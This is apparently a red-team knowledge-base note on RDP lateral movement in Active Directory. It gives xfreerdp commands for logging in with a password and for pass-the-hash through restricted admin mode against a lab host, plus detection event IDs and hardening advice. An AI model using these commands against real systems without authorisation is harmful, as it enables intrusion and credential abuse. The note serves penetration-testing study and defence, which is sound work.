---
note_id: AD-5-06
title: "RDP lateral movement & session hijacking"
type: technique
phase: lateral
mitre: [T1021.001, T1563.002]
impact_tier: standard
state_modifying: false
canvas_node_id: 6fa65f26cb62
tags: [active-directory, technique, phase/lateral, mitre/T1021.001, mitre/T1563.002]
---

# RDP lateral movement & session hijacking

**MITRE:** `T1021.001 / T1563.002`  |  **Phase:** `lateral`
> **Detection:** 4624 type 10; tscon.exe invocation.

---

### Affected object / attribute
**RDP logon** on the target.

### Concept (deep)
RDP with a password, hash (`/pth`), or pass-the-ticket; **restricted admin mode** enables PTH to RDP; NLA determines feasibility.

### Commands
```bash
# ── RDP with password ────────────────────────────────────────────────
xfreerdp /v:10.10.10.6 /u:admin /p:'Password123!' /cert-ignore /dynamic-resolution

# ── RDP with hash (restricted admin) ────────────────────────────────
xfreerdp /v:10.10.10.6 /u:admin /pth:<nt> /cert-ignore

# ── Native restricted admin ─────────────────────────────────────────
mstsc /restrictedAdmin /v:10.10.10.6
```

### Detection
**4624 type 10**; **1149** (RDP auth); source IP baseline; disable Restricted Admin unless required; NLA + MFA.

---

## Connections
- **Parent MOC:** [[05 - Lateral Movement]]
- **Upstream / Prerequisites:** [[Pass-the-ticket]] *(Restricted Admin)*
- **Downstream / Next Steps:** [[M5 - Multi-Host - DC Access]] *(GUI / hijack)*
- **Visual Map:** [[AD.canvas]]
